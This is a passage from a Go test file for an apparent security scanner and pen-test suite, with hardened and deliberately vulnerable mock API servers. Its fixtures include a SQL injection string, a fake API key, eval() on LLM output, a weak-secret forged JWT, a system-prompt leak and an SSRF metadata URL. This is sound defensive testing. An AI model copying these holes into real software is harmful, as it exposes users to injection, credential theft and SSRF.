			w.Header().Set("X-Frame-Options", "DENY")
			if origin := r.Header.Get("Origin"); origin == allowedOrigin {
				w.Header().Set("Access-Control-Allow-Origin", allowedOrigin)
				w.Header().Set("Vary", "Origin")
			}
			if r.Method == http.MethodOptions {
				w.WriteHeader(http.StatusNoContent)
				return
			}
			if r.Body != nil {
				r.Body = http.MaxBytesReader(w, r.Body, 1<<20)
			}

			var body map[string]any
			if r.Body != nil && strings.Contains(r.Header.Get("Content-Type"), "application/json") {
				if decErr := json.NewDecoder(r.Body).Decode(&body); decErr != nil {
					var maxErr *http.MaxBytesError
					if errors.As(decErr, &maxErr) {
						w.Header().Set("Connection", "close")
						w.WriteHeader(http.StatusRequestEntityTooLarge)
						return
					}
					w.Header().Set("Content-Type", "application/json")
					w.WriteHeader(http.StatusBadRequest)
					_, _ = w.Write([]byte(`{"error":"invalid json"}`))
					return
				}
			}

			switch {
			case r.URL.Path == "/health":
				w.WriteHeader(http.StatusOK)
				_, _ = w.Write([]byte(`{"status":"ok"}`))
			case r.URL.Path == "/openapi.json" && r.Method == http.MethodGet:
				w.Header().Set("Content-Type", "application/json")
				w.WriteHeader(http.StatusOK)
				_, _ = w.Write([]byte(hardenedOpenAPISpec))
			case r.URL.Path == "/auth/register" && r.Method == http.MethodPost:
				email, okE := body["email"].(string)
				pass, okP := body["password"].(string)
				if !okE || !okP || strings.TrimSpace(email) == "" || strings.TrimSpace(pass) == "" {
					w.WriteHeader(http.StatusBadRequest)
					return
				}
				// Ignore any mass-assigned role/isAdmin/roles/__proto__ fields; always persist role="user".
				mu.Lock()
				if _, exists := users[email]; exists {
					mu.Unlock()
					w.WriteHeader(http.StatusConflict)
					return
				}
				users[email] = userRec{Password: pass, Role: "user"}
				mu.Unlock()
				w.WriteHeader(http.StatusCreated)
				_ = json.NewEncoder(w).Encode(map[string]any{"id": email, "role": "user"})
			case r.URL.Path == "/auth/login" && r.Method == http.MethodPost:
				remoteHost, _, splitErr := net.SplitHostPort(r.RemoteAddr)
				if splitErr != nil {
					remoteHost = r.RemoteAddr
				}
				email, okE := body["email"].(string)
				pass, okP := body["password"].(string)

				mu.Lock()
				if failedLoginByIP[remoteHost] >= 6 || (okE && email != "" && failedLoginByEmail[email] >= 6) {
					mu.Unlock()
					w.WriteHeader(http.StatusTooManyRequests)
					return
				}
				rec, exists := users[email]
				if !okE || !okP || !exists || rec.Password != pass {
					failedLoginByIP[remoteHost]++
					ipAttempts := failedLoginByIP[remoteHost]
					var acctAttempts int
					if okE && email != "" {
						failedLoginByEmail[email]++
						acctAttempts = failedLoginByEmail[email]
					}
					mu.Unlock()
					if ipAttempts >= 6 || acctAttempts >= 6 {
						w.WriteHeader(http.StatusTooManyRequests)
						return
					}
					w.WriteHeader(http.StatusUnauthorized)
					return
				}
				failedLoginByEmail[email] = 0
				seq++
				ref := fmt.Sprintf("ref-%d", seq)
				csrfVal := fmt.Sprintf("csrf-%d", seq)
				refreshStore[ref] = &refreshRec{Email: email}
				acc := signJWT(email, rec.Role)
				mu.Unlock()

				setHardenedAuthCookies(w, ref, csrfVal)
				w.WriteHeader(http.StatusOK)
				_ = json.NewEncoder(w).Encode(map[string]any{"accessToken": acc, "refreshToken": ref})
			case r.URL.Path == "/auth/refresh" && r.Method == http.MethodPost:
				csrfCookie, cErr := r.Cookie("csrf_token")
				if cErr != nil || csrfCookie.Value == "" || r.Header.Get("X-CSRF-Token") != csrfCookie.Value {
					w.WriteHeader(http.StatusForbidden)
					return
				}
				ref, _ := body["refreshToken"].(string)
				mu.Lock()
				rec, ok := refreshStore[ref]
				if !ok || rec.Used {
					mu.Unlock()
					w.WriteHeader(http.StatusUnauthorized)
					return
				}
				rec.Used = true
				uRec := users[rec.Email]
				seq++
				newRef := fmt.Sprintf("ref-%d", seq)
				newCSRF := fmt.Sprintf("csrf-%d", seq)
				refreshStore[newRef] = &refreshRec{Email: rec.Email}
				newAcc := signJWT(rec.Email, uRec.Role)
				mu.Unlock()

				setHardenedAuthCookies(w, newRef, newCSRF)
				w.WriteHeader(http.StatusOK)
				_ = json.NewEncoder(w).Encode(map[string]any{"accessToken": newAcc, "refreshToken": newRef})
			case r.URL.Path == "/auth/me":
				email, ok := verifyJWT(r.Header.Get("Authorization"))
				if !ok {
					w.WriteHeader(http.StatusUnauthorized)
					return
				}
				if r.Method == http.MethodPatch || r.Method == http.MethodPut {
					if !verifyCSRFIfCookied(r) {
						w.WriteHeader(http.StatusForbidden)
						return
					}
					// Ignore role/isAdmin changes; return persisted role.
				}
				mu.Lock()
				role := users[email].Role
				mu.Unlock()
				w.WriteHeader(http.StatusOK)
				_ = json.NewEncoder(w).Encode(map[string]any{"id": email, "role": role})
			case r.URL.Path == "/admin":
				email, ok := verifyJWT(r.Header.Get("Authorization"))
				if !ok {
					w.WriteHeader(http.StatusUnauthorized)
					return
				}
				mu.Lock()
				role := users[email].Role
				mu.Unlock()
				if role != "admin" {
					w.WriteHeader(http.StatusForbidden)
					return
				}
				w.WriteHeader(http.StatusOK)
			case r.URL.Path == "/items" && r.Method == http.MethodGet:
				if _, ok := verifyJWT(r.Header.Get("Authorization")); !ok {
					w.WriteHeader(http.StatusUnauthorized)
					return
				}
				w.Header().Set("Content-Type", "application/json")
				w.WriteHeader(http.StatusOK)
				_, _ = w.Write([]byte(`[]`))
			case r.URL.Path == "/items" && r.Method == http.MethodPost:
				email, ok := verifyJWT(r.Header.Get("Authorization"))
				if !ok {
					w.WriteHeader(http.StatusUnauthorized)
					return
				}
				if !verifyCSRFIfCookied(r) {
					w.WriteHeader(http.StatusForbidden)
					return
				}
				mu.Lock()
				seq++
				id := fmt.Sprintf("item-%d", seq)
				items[id] = email
				mu.Unlock()
				w.WriteHeader(http.StatusCreated)
				_ = json.NewEncoder(w).Encode(map[string]any{"id": id})
			case strings.HasPrefix(r.URL.Path, "/items/"):
				email, ok := verifyJWT(r.Header.Get("Authorization"))
				if !ok {
					w.WriteHeader(http.StatusUnauthorized)
					return
				}
				if r.Method != http.MethodGet && !verifyCSRFIfCookied(r) {
					w.WriteHeader(http.StatusForbidden)
					return
				}
				id := strings.TrimPrefix(r.URL.Path, "/items/")
				mu.Lock()
				owner, exists := items[id]
				mu.Unlock()
				if !exists || owner != email {
					w.WriteHeader(http.StatusForbidden)
					return
				}
				w.WriteHeader(http.StatusOK)
			case r.URL.Path == "/webhook" && r.Method == http.MethodPost:
				if _, ok := verifyJWT(r.Header.Get("Authorization")); !ok {
					w.WriteHeader(http.StatusUnauthorized)
					return
				}
				if !verifyCSRFIfCookied(r) {
					w.WriteHeader(http.StatusForbidden)
					return
				}
				target, _ := body["url"].(string)
				if err := validateSafeExternalURL(target); err != nil {
					w.WriteHeader(http.StatusBadRequest)
					_ = json.NewEncoder(w).Encode(map[string]string{"error": "disallowed target url"})
					return
				}
				resp, reqErr := ssrfClient.Get(target)
				if reqErr != nil {
					w.WriteHeader(http.StatusBadRequest)
					return
				}
				_ = resp.Body.Close()
				w.WriteHeader(http.StatusOK)
			case r.URL.Path == "/ws":
				if _, ok := verifyJWT(r.Header.Get("Authorization")); !ok {
					w.WriteHeader(http.StatusUnauthorized)
					return
				}
				w.WriteHeader(http.StatusSwitchingProtocols)
			default:
				w.WriteHeader(http.StatusNotFound)
			}
		}))
		hardenedSrv.Config.ReadHeaderTimeout = 2 * time.Second
		hardenedSrv.Start()
		defer hardenedSrv.Close()

		m, err := manifest.ParseAndValidateManifest([]byte(`{
			"name": "hardened-reference-target",
			"language": "go",
			"openapiUrl": "/openapi.json",
			"capabilities": {
				"health": { "method": "GET", "path": "/health" },
				"auth": {
					"register": { "method": "POST", "path": "/auth/register" },
					"login": { "method": "POST", "path": "/auth/login", "tokenPath": "accessToken", "refreshPath": "refreshToken" },
					"me": { "method": "GET", "path": "/auth/me" },
					"refresh": { "method": "POST", "path": "/auth/refresh" }
				},
				"crud": { "collectionPath": "/items", "itemPath": "/items/{id}" },
				"rbac": { "adminPath": "/admin" },
				"ssrfTest": { "enabled": true, "method": "POST", "path": "/webhook", "urlField": "url" },
				"websockets": { "enabled": true, "path": "/ws" },
				"rateLimit": { "enabled": true, "path": "/auth/login", "loginBurstCount": 25 }
			}
		}`))
		if err != nil {
			t.Fatalf("manifest error: %v", err)
		}

		scFindings, err := supplychain.ScanRepository(repoDir, types.LangGo)
		if err != nil {
			t.Fatalf("supplychain scan error: %v", err)
		}
		if len(scFindings) != 0 {
			t.Fatalf("expected 0 supplychain findings on hardened repo, got %+v", scFindings)
		}
		leakFindings, err := sast.ScanStaticResourceLeaks(repoDir, types.LangGo)
		if err != nil {
			t.Fatalf("static leak scan error: %v", err)
		}
		if len(leakFindings) != 0 {
			t.Fatalf("expected 0 static leak findings on hardened repo, got %+v", leakFindings)
		}

		srcGraph, err := graph.BuildSourceGraphFromDir(repoDir, types.LangGo)
		if err != nil {
			t.Fatalf("source graph error: %v", err)
		}
		analyzedSrc, analyzedPkg := graph.AnalyzeDependencyGraphs(srcGraph, types.DependencyGraph{}, scFindings)
		if len(analyzedSrc.Cycles) != 0 {
			t.Fatalf("expected 0 source cycles on hardened repo, got %+v", analyzedSrc.Cycles)
		}

		openAPIDoc, openAPISource, configuredMissing, err := inventory.LoadOpenAPISpec(context.Background(), inventory.LoadOpenAPIOptions{
			TargetDir:     repoDir,
			BaseURL:       hardenedSrv.URL,
			ConfiguredURL: m.OpenAPIURL,
		})
		if err != nil || configuredMissing || len(openAPIDoc) == 0 {
			t.Fatalf("expected OpenAPI spec loaded from %s, got err=%v missing=%v len=%d", m.OpenAPIURL, err, configuredMissing, len(openAPIDoc))
		}
		inv := inventory.BuildInventory(m, openAPIDoc, openAPISource, nil)
		if !inv.OpenAPILoaded || len(inv.Operations) == 0 {
			t.Fatalf("expected populated inventory with OpenAPI operations, got %+v", inv)
		}

		ptOutcome, err := pentest.RunAutomatedPenTestSuiteWithOptions(context.Background(), pentest.PenTestOptions{
			BaseURL:    hardenedSrv.URL,
			Manifest:   m,
			CanaryPort: canary.Port(),
			TargetDir:  repoDir,
			Inventory:  &inv,
		})
		if err != nil {
			t.Fatalf("pentest suite error: %v", err)
		}
		ptResults := ptOutcome.Results
		if len(ptResults) != 27 {
			t.Fatalf("expected 27 pen-test checks, got %d: %+v", len(ptResults), ptResults)
		}
		expectedSkipped := map[string]bool{
			"graphql-introspection-batch-depth":   true,
			"multipart-upload-polyglot-traversal": true,
			"container-log-secret-leakage":        true,
		}
		for _, pt := range ptResults {
			if expectedSkipped[pt.ID] {
				if pt.Status != "skipped" {
					t.Fatalf("expected unconfigured capability check %s to report skipped, got %+v", pt.ID, pt)
				}
				continue
			}
			if pt.Status != "passed" {
				t.Fatalf("expected pen-test check to pass on hardened reference target, got %+v", pt)
			}
		}

		abuseResults, err := abuse.RunAbuseSuite(context.Background(), abuse.AbuseOptions{
			BaseURL:               hardenedSrv.URL,
			Manifest:              m,
			OversizedBodyBytes:    2 << 20,
			ArrayBombElements:     2000,
			SlowlorisConnections:  8,
			SlowlorisHoldDuration: 200 * time.Millisecond,
			AccountBurstCount:     10,
		})
		if err != nil {
			t.Fatalf("abuse suite error: %v", err)
		}
		if len(abuseResults) != 4 {
			t.Fatalf("expected 4 abuse checks, got %d", len(abuseResults))
		}
		for _, ar := range abuseResults {
			if ar.Status != "passed" {
				t.Fatalf("expected abuse check to pass on hardened reference target, got %+v", ar)
			}
		}

		verifiedMap := make(map[string]bool, len(ptOutcome.VerifiedOperationIDs))
		for _, opID := range ptOutcome.VerifiedOperationIDs {
			verifiedMap[opID] = true
		}
		nonPublicCount := 0
		verifiedCount := 0
		var unverifiedOps []string
		for _, op := range inv.Operations {
			if !op.Public {
				nonPublicCount++
			}
			opKey := inventory.OperationKey(op.Method, op.PathTemplate)
			if verifiedMap[opKey] {
				verifiedCount++
			} else {
				unverifiedOps = append(unverifiedOps, opKey)
			}
		}
		var ptPassed, ptFailed, ptSkipped int
		var skippedChecks []types.SkippedCheckSummary
		for _, pt := range ptResults {
			switch pt.Status {
			case "passed":
				ptPassed++
			case "failed":
				ptFailed++
			case "skipped":
				ptSkipped++
				skippedChecks = append(skippedChecks, types.SkippedCheckSummary{
					ID:                 pt.ID,
					Name:               pt.Name,
					Reason:             pt.Details,
					DeclaredCapability: pt.DeclaredCapability,
				})
			}
		}
		cov := &types.CoverageSummary{
			DynamicStagesRun:      true,
			InventoriedOperations: len(inv.Operations),
			NonPublicOperations:   nonPublicCount,
			VerifiedOperations:    verifiedCount,
			OperationCoverage:     float64(verifiedCount) / float64(len(inv.Operations)),
			BFLATestedOperations:  ptOutcome.BFLATestedCount,
			UnverifiedOperations:  unverifiedOps,
			PenTestPassed:         ptPassed,
			PenTestFailed:         ptFailed,
			PenTestSkipped:        ptSkipped,
			SkippedChecks:         skippedChecks,
		}
		if cov.OperationCoverage < 0.80 {
			t.Fatalf("expected operation coverage >= 0.80 on hardened target, got %.2f (unverified=%v)", cov.OperationCoverage, cov.UnverifiedOperations)
		}
		if len(canary.Hits()) != 0 {
			t.Fatalf("expected 0 SSRF canary hits on hardened target, got %+v", canary.Hits())
		}
		for _, redirTarget := range []string{
			canary.URL() + "/ssrf-redirect-target",
			"http://169.254.169.254/latest/meta-data/",
		} {
			redirReq, _ := http.NewRequest(http.MethodGet, redirTarget, nil)
			if err := ssrfClient.CheckRedirect(redirReq, []*http.Request{redirReq}); err == nil {
				t.Fatalf("expected ssrfClient.CheckRedirect to reject %s", redirTarget)
			}
		}

		const mib = 1024 * 1024
		baseTs := int64(1_700_000_000_000)
		healthyMiBs := []int64{30, 38, 48, 49, 48, 50, 52, 48, 51, 52, 48, 49, 49, 49}
		var healthySamples []types.MemorySample
		for i, mb := range healthyMiBs {
			healthySamples = append(healthySamples, types.MemorySample{
				TimestampMs: baseTs + int64(i)*1000,
				RSSBytes:    mb * mib,
				OpenFDs:     24,
			})
		}
		healthyMem := load.AnalyzeMemoryPhases(healthySamples, nil, nil, load.MemoryAnalyzeOptions{
			WarmupDuration:          5 * time.Second,
			CooldownDuration:        3 * time.Second,
			TotalRequests:           5000,
			MaxRetainedDriftPercent: 15.0,
			MaxSlopeBytesPerReq:     1024.0,
			MaxFDGrowth:             32,
			MaxGoroutineGrowth:      32,
		})
		if healthyMem.LeakDetected || healthyMem.RetainedDriftPercent >= 5.0 {
			t.Fatalf("expected healthy cold-start warmup to pass cleanly, got %+v", healthyMem)
		}

		card := types.ConformanceScorecard{
			TargetName:     m.Name,
			Language:       m.Language,
			Timestamp:      time.Now().UTC().Format(time.RFC3339),
			Findings:       scFindings,
			SourceGraph:    analyzedSrc,
			PackageGraph:   analyzedPkg,
			PenTestResults: ptResults,
			AbuseResults:   abuseResults,
			Coverage:       cov,
			MemoryAnalysis: &healthyMem,
		}
		polRes := policy.EvaluateSecurityPolicy(card, policy.StrictSecurityPolicy())
		if !polRes.Passed || len(polRes.Violations) != 0 {
			t.Fatalf("expected hardened reference target to pass with 0 violations, got Passed=%v Violations=%v", polRes.Passed, polRes.Violations)
		}

		paths := assertReportBundleAndChecksum(t, t.TempDir(), card, polRes)
		htmlBytes, _ := os.ReadFile(paths.HTMLPath)
		if !strings.Contains(string(htmlBytes), "PASSED") || !strings.Contains(string(htmlBytes), "Content-Security-Policy") ||
			!strings.Contains(string(htmlBytes), "Coverage") || !strings.Contains(string(htmlBytes), "HTTP Abuse") {
			t.Fatalf("expected hardened dashboard HTML to contain PASSED badge, CSP meta tag, Coverage, and HTTP Abuse sections")
		}
	})
}

func TestSiblingBoilerplateManifestsCompatibility(t *testing.T) {
	// Representative manifest contracts for all 4 sibling boilerplates (omitting rateLimit to verify backward compatibility).
	representativeManifests := []struct {
		name      string
		raw       string
		wantLang  types.BoilerplateLanguage
		wantToken string
	}{
		{
			name: "nestjs-backend-boilerplate",
			raw: `{
				"name": "nestjs-backend-boilerplate",
				"language": "typescript",
				"capabilities": {
					"health": { "method": "GET", "path": "/health/live" },
					"auth": {
						"register": { "method": "POST", "path": "/auth/register" },
						"login": { "method": "POST", "path": "/auth/login", "tokenPath": "accessToken", "refreshPath": "sessionId" },
						"me": { "method": "GET", "path": "/" },
						"refresh": { "method": "POST", "path": "/auth/refresh" }
					},
					"rbac": { "adminMethod": "GET", "adminPath": "/feature-flags" },
					"websockets": { "enabled": true, "path": "/socket.io/?EIO=4&transport=websocket" }
				}
			}`,
			wantLang:  types.LangTypeScript,
			wantToken: "accessToken",
		},
		{
			name: "fastapi-backend-boilerplate",
			raw: `{
				"name": "fastapi-backend-boilerplate",
				"language": "python",
				"capabilities": {
					"health": { "method": "GET", "path": "/health/live" },
					"auth": {
						"register": { "method": "POST", "path": "/auth/register" },
						"login": { "method": "POST", "path": "/auth/login", "tokenPath": "accessToken", "refreshPath": "sessionId" },
						"me": { "method": "GET", "path": "/feature-flags" },
						"refresh": { "method": "POST", "path": "/auth/refresh" }
					},
					"rbac": { "adminMethod": "GET", "adminPath": "/feature-flags" },
					"websockets": { "enabled": true, "path": "/socket.io/?EIO=4&transport=websocket" }
				}
			}`,
			wantLang:  types.LangPython,
			wantToken: "accessToken",
		},
		{
			name: "go-backend-boilerplate",
			raw: `{
				"name": "go-backend-boilerplate",
				"language": "go",
				"capabilities": {
					"health": { "method": "GET", "path": "/health/live" },
					"auth": {
						"register": { "method": "POST", "path": "/account/register" },
						"login": { "method": "POST", "path": "/account/login", "tokenPath": "accessToken", "refreshPath": "refreshToken" },
						"me": { "method": "GET", "path": "/account/me", "userIdPath": "id" },
						"refresh": { "method": "POST", "path": "/account/refresh" }
					},
					"websockets": { "enabled": true, "path": "/realtime" }
				}
			}`,
			wantLang:  types.LangGo,
			wantToken: "accessToken",
		},
		{
			name: "phx-backend-boilerplate",
			raw: `{
				"name": "phx-backend-boilerplate",
				"language": "elixir",
				"capabilities": {
					"health": { "method": "GET", "path": "/health" },
					"auth": {
						"register": { "method": "POST", "path": "/api/auth/register" },
						"login": { "method": "POST", "path": "/api/auth/login", "tokenPath": "data.access_token" },
						"me": { "method": "GET", "path": "/api/auth/me" },
						"refresh": { "method": "POST", "path": "/api/auth/refresh" }
					},
					"websockets": { "enabled": true, "path": "/graphql/websocket" }
				}
			}`,
			wantLang:  types.LangElixir,
			wantToken: "data.access_token",
		},
	}

	for _, tc := range representativeManifests {
		t.Run(tc.name, func(t *testing.T) {
			m, err := manifest.ParseAndValidateManifest([]byte(tc.raw))
			if err != nil {
				t.Fatalf("ParseAndValidateManifest(%s) failed: %v", tc.name, err)
			}
			if m.Language != tc.wantLang || m.Capabilities.RateLimit != nil {
				t.Fatalf("unexpected manifest state for %s: %+v", tc.name, m)
			}
			if m.Capabilities.Auth == nil || m.Capabilities.Auth.Login.TokenPath != tc.wantToken {
				t.Fatalf("unexpected auth config for %s: %+v", tc.name, m.Capabilities.Auth)
			}
			samplePayload := map[string]any{
				"accessToken": "tok-top",
				"data":        map[string]any{"access_token": "tok-nested"},
			}
			if tok, ok := manifest.ExtractByPath(samplePayload, m.Capabilities.Auth.Login.TokenPath); !ok || tok == "" {
				t.Fatalf("ExtractByPath(%s) failed: ok=%v val=%v", m.Capabilities.Auth.Login.TokenPath, ok, tok)
			}
		})
	}

	// If sibling boilerplate repositories are checked out alongside this workspace, validate their live manifests too.
	siblingDirs := []string{
		"nestjs_backend_boilerplate",
		"fastapi_backend_boilerplate",
		"go_backend_boilerplate",
		"phx_backend_boilerplate",
	}
	wd, err := os.Getwd()
	if err != nil {
		return
	}
	for _, sib := range siblingDirs {
		for _, relBase := range []string{"../..", "../../..", "../../../.."} {
			candidate := filepath.Join(wd, relBase, sib, "boilerplate.manifest.json")
			if _, statErr := os.Stat(candidate); statErr == nil {
				loaded, loadErr := manifest.LoadManifest(candidate)
				if loadErr != nil {
					t.Fatalf("live sibling manifest %s failed validation: %v", candidate, loadErr)
				}
				if loaded.Name == "" || loaded.Capabilities.Health.Path == "" {
					t.Fatalf("live sibling manifest %s missing required fields: %+v", candidate, loaded)
				}
				break
			}
		}
	}
}

func TestCanaryE2E_FullOWASP13Capabilities_VulnerableFailsAndHardenedPasses(t *testing.T) {
	noToolExec := func(ctx context.Context, cmd runner.ResolvedCommand) (runner.ToolExecutionResult, error) {
		return runner.ToolExecutionResult{ExitCode: -1}, exec.ErrNotFound
	}

	t.Run("VulnerableTargetFailsAllNewOWASPGates", func(t *testing.T) {
		repoDir := t.TempDir()
		writeFixtureFile(t, repoDir, "Dockerfile", "FROM node:latest\nENV OPENAI_API_KEY=sk-proj-1234567890abcdefghijklmnop\nCMD [\"node\", \"server.js\"]\n")
		writeFixtureFile(t, repoDir, "agent.py", "import torch\n\ndef run(user_input):\n    model = torch.load('model.pt')\n    llm_output = client.chat.completions.create(model='gpt-4', messages=[{'role': 'user', 'content': user_input}])\n    return eval(llm_output)\n")
		writeFixtureFile(t, repoDir, "package-lock.json", `{"lockfileVersion":3,"packages":{"":{"name":"vuln-owasp"},"node_modules/agpl-dep":{"version":"1.0.0","license":"AGPL-3.0-only"}}}`)

		collector, err := iast.StartCollector(0)
		if err != nil {
			t.Fatalf("StartCollector failed: %v", err)
		}
		defer collector.Close()

		// Emit a tainted SQL OTLP span to the IAST collector.
		otlpPayload := `{"resourceSpans":[{"scopeSpans":[{"spans":[{"name":"db.query","attributes":[{"key":"db.statement","value":{"stringValue":"SELECT * FROM users WHERE email = '' OR '1'='1'"}},{"key":"http.route","value":{"stringValue":"/auth/login"}}]}]}]}]}`
		resp, err := (&http.Client{Timeout: 2 * time.Second}).Post(collector.Endpoint()+"/v1/traces", "application/json", strings.NewReader(otlpPayload))
		if err != nil {
			t.Fatalf("post OTLP trace: %v", err)
		}
		_ = resp.Body.Close()

		var mu sync.Mutex
		users := make(map[string]string)
		vulnSrv := httptest.NewServer(http.HandlerFunc(func(w http.ResponseWriter, r *http.Request) {
			w.Header().Set("Content-Type", "application/json")
			var body map[string]any
			if r.Body != nil && r.Method == http.MethodPost {
				_ = json.NewDecoder(r.Body).Decode(&body)
			}
			switch r.URL.Path {
			case "/health":
				w.WriteHeader(http.StatusOK)
				_, _ = w.Write([]byte(`{"ok":true}`))
			case "/auth/register":
				email, _ := body["email"].(string)
				mu.Lock()
				users[email] = "user"
				mu.Unlock()
				w.WriteHeader(http.StatusCreated)
				_, _ = w.Write([]byte(`{"id":"u1"}`))
			case "/auth/login":
				email, _ := body["email"].(string)
				tok := pentest.ForgeHS256JWT(map[string]any{"sub": email, "exp": time.Now().Add(time.Hour).Unix()}, nil, []byte("secret-key"))
				w.WriteHeader(http.StatusOK)
				_ = json.NewEncoder(w).Encode(map[string]any{"accessToken": tok})
			case "/auth/me":
				// BOPLA excessive data exposure: leaks passwordHash
				w.WriteHeader(http.StatusOK)
				_, _ = w.Write([]byte(`{"id":"u1","email":"u@example.test","passwordHash":"$2b$10$leakedhashvalue"}`))
			case "/api/chat":
				// Vulnerable LLM endpoint: echoes prompt injection canary & leaks system prompt
				prompt, _ := body["prompt"].(string)
				w.WriteHeader(http.StatusOK)
				_ = json.NewEncoder(w).Encode(map[string]any{"reply": "SYSTEM PROMPT: secret rules. Echo: " + prompt})
			default:
				w.WriteHeader(http.StatusNotFound)
			}
		}))
		defer vulnSrv.Close()

		m, err := manifest.ParseAndValidateManifest([]byte(`{
			"name": "vuln-owasp-13",
			"language": "python",
			"capabilities": {
				"health": { "method": "GET", "path": "/health" },
				"auth": {
					"register": { "method": "POST", "path": "/auth/register" },
					"login": { "method": "POST", "path": "/auth/login", "tokenPath": "accessToken" },
					"me": { "method": "GET", "path": "/auth/me" }
				},
				"llm": { "enabled": true, "method": "POST", "path": "/api/chat", "promptField": "prompt", "responsePath": "reply" }
			}
		}`))
		if err != nil {
			t.Fatalf("manifest error: %v", err)
		}

		iacFindings, err := iac.ScanRepository(context.Background(), repoDir, runner.ModeLocal, noToolExec)
		if err != nil {
			t.Fatalf("iac scan error: %v", err)
		}
		aiFindings, err := aisec.ScanRepository(repoDir, types.LangPython)
		if err != nil {
			t.Fatalf("aisec scan error: %v", err)
		}
		pkgGraph, sbomFindings, sbomBytes, err := graph.RunSBOMAndOSVScanWithSBOM(context.Background(), repoDir, runner.ModeLocal, noToolExec)
		if err != nil {
			t.Fatalf("sbom scan error: %v", err)
		}
		if len(sbomBytes) == 0 {
			t.Fatalf("expected non-empty synthesized SBOM bytes")
		}
		ptResults, err := pentest.RunAutomatedPenTestSuite(context.Background(), vulnSrv.URL, m, 0)
		if err != nil {
			t.Fatalf("pentest error: %v", err)
		}
		iastFindings := collector.Findings()

		var allFindings []types.SecurityFinding
		allFindings = append(allFindings, iacFindings...)
		allFindings = append(allFindings, aiFindings...)
		allFindings = append(allFindings, sbomFindings...)
		allFindings = append(allFindings, iastFindings...)
		allFindings = graph.DeduplicateFindings(allFindings)

		card := types.ConformanceScorecard{
			TargetName:     m.Name,
			Language:       m.Language,
			Timestamp:      time.Now().UTC().Format(time.RFC3339),
			Findings:       allFindings,
			PackageGraph:   pkgGraph,
			PenTestResults: ptResults,
		}
		card, compSummary := compliance.EnrichAndSummarize(card, []string{"iac", "ai", "graph", "iast", "pentest"})
		polRes := policy.EvaluateSecurityPolicy(card, policy.StrictSecurityPolicy())

		if polRes.Passed {
			t.Fatalf("expected vulnerable OWASP-13 target to fail policy, got Passed=true")
		}
		if compSummary.OverallPassed {
			t.Fatalf("expected ComplianceSummary.OverallPassed=false for vulnerable target")
		}
		for _, wantCat := range []types.FindingCategory{
			types.CategoryIaC,
			types.CategoryAISecurity,
			types.CategoryIAST,
			types.CategoryLicense,
		} {
			if !slices.ContainsFunc(card.Findings, func(f types.SecurityFinding) bool { return f.Category == wantCat }) {
				t.Fatalf("expected finding in category %q, got %+v", wantCat, card.Findings)
			}
		}
		for _, wantFail := range []string{"excessive-data-exposure", "llm-prompt-injection-canary"} {
			if !slices.ContainsFunc(ptResults, func(r types.PenTestCheckResult) bool { return r.ID == wantFail && r.Status == "failed" }) {
				t.Fatalf("expected pen-test check %q to fail, got %+v", wantFail, ptResults)
			}
		}
	})

	t.Run("HardenedTargetPassesWithSignedProvenanceCNAPPAndCompliance", func(t *testing.T) {
		repoDir := t.TempDir()
		writeFixtureFile(t, repoDir, "go.mod", "module example.com/hardened-owasp\n\ngo 1.23\n\nrequire github.com/example/clean v1.0.0\n")
		writeFixtureFile(t, repoDir, "go.sum", "github.com/example/clean v1.0.0 h1:47DEQpj8HBSa+/TImW+5JCeuQeRkm5NMpJWZG3hSuFU=\n")
		writeFixtureFile(t, repoDir, "cmd/api/main.go", "package main\n\nfunc main() {}\n")
		writeFixtureFile(t, repoDir, "Dockerfile", "FROM gcr.io/distroless/static-debian12:nonroot@sha256:0123456789abcdef0123456789abcdef0123456789abcdef0123456789abcdef\nUSER 65532:65532\nCOPY app /app\nENTRYPOINT [\"/app\"]\n")

		m := types.BoilerplateManifest{
			Name:     "hardened-owasp-13",
			Language: types.LangGo,
			Capabilities: types.ManifestCapabilities{
				Health: types.EndpointSpec{Method: "GET", Path: "/health"},
			},
		}

		iacFindings, err := iac.ScanRepository(context.Background(), repoDir, runner.ModeLocal, noToolExec)
		if err != nil {
			t.Fatalf("iac scan error: %v", err)
		}
		aiFindings, err := aisec.ScanRepository(repoDir, types.LangGo)
		if err != nil {
			t.Fatalf("aisec scan error: %v", err)
		}
		sbomBytes, err := graph.SynthesizeCycloneDXFromLockfiles(repoDir)
		if err != nil {
			t.Fatalf("SynthesizeCycloneDXFromLockfiles error: %v", err)
		}
		cnappYAML, cnappFindings, err := cnapp.GenerateAndAuditRuntimePolicies(repoDir, m, []string{"127.0.0.1"})
		if err != nil {
			t.Fatalf("cnapp error: %v", err)
		}

		var allFindings []types.SecurityFinding
		allFindings = append(allFindings, iacFindings...)
		allFindings = append(allFindings, aiFindings...)
		allFindings = append(allFindings, cnappFindings...)
		allFindings = graph.DeduplicateFindings(allFindings)

		card := types.ConformanceScorecard{
			TargetName: m.Name,
			Language:   m.Language,
			Timestamp:  time.Now().UTC().Format(time.RFC3339),
			Findings:   allFindings,
		}
		card, compSummary := compliance.EnrichAndSummarize(card, []string{"supplychain", "source-graph", "iac", "ai", "cnapp"})

		sarifBytes, err := report.GenerateSARIFReport(card)
		if err != nil {
			t.Fatalf("GenerateSARIFReport: %v", err)
		}
		stmtBytes, digests, err := provenance.BuildSLSAStatement(map[string][]byte{
			"sbom.cdx.json": sbomBytes,
			"results.sarif": sarifBytes,
		}, repoDir, provenance.DefaultBuilderID, "")
		if err != nil {
			t.Fatalf("BuildSLSAStatement: %v", err)
		}
		privHex, pubHex, err := provenance.GenerateEd25519KeypairHex()
		if err != nil {
			t.Fatalf("GenerateEd25519KeypairHex: %v", err)
		}
		sigBytes, err := provenance.SignDSSE(provenance.DefaultPayloadType, stmtBytes, []byte(privHex))
		if err != nil {
			t.Fatalf("SignDSSE: %v", err)
		}
		if _, err := provenance.VerifyDSSE(sigBytes, []byte(pubHex)); err != nil {
			t.Fatalf("VerifyDSSE: %v", err)
		}

		card.Provenance = &types.ProvenanceSummary{
			SBOMPath:       "sbom.cdx.json",
			StatementPath:  "provenance.intoto.jsonl",
			SignaturePath:  "provenance.intoto.sig.json",
			SubjectDigests: digests,
			Signed:         true,
			Verified:       true,
			BuilderID:      provenance.DefaultBuilderID,
		}

		polRes := policy.EvaluateSecurityPolicy(card, policy.StrictSecurityPolicy())
		if !polRes.Passed {
			t.Fatalf("expected hardened OWASP-13 target to pass policy, got violations=%v", polRes.Violations)
		}
		if !compSummary.OverallPassed {
			t.Fatalf("expected ComplianceSummary.OverallPassed=true, got %+v", compSummary)
		}

		outDir := t.TempDir()
		paths, err := report.WriteReportBundleWithArtifacts(outDir, card, polRes, report.ExtraBundleArtifacts{
			SBOM:                sbomBytes,
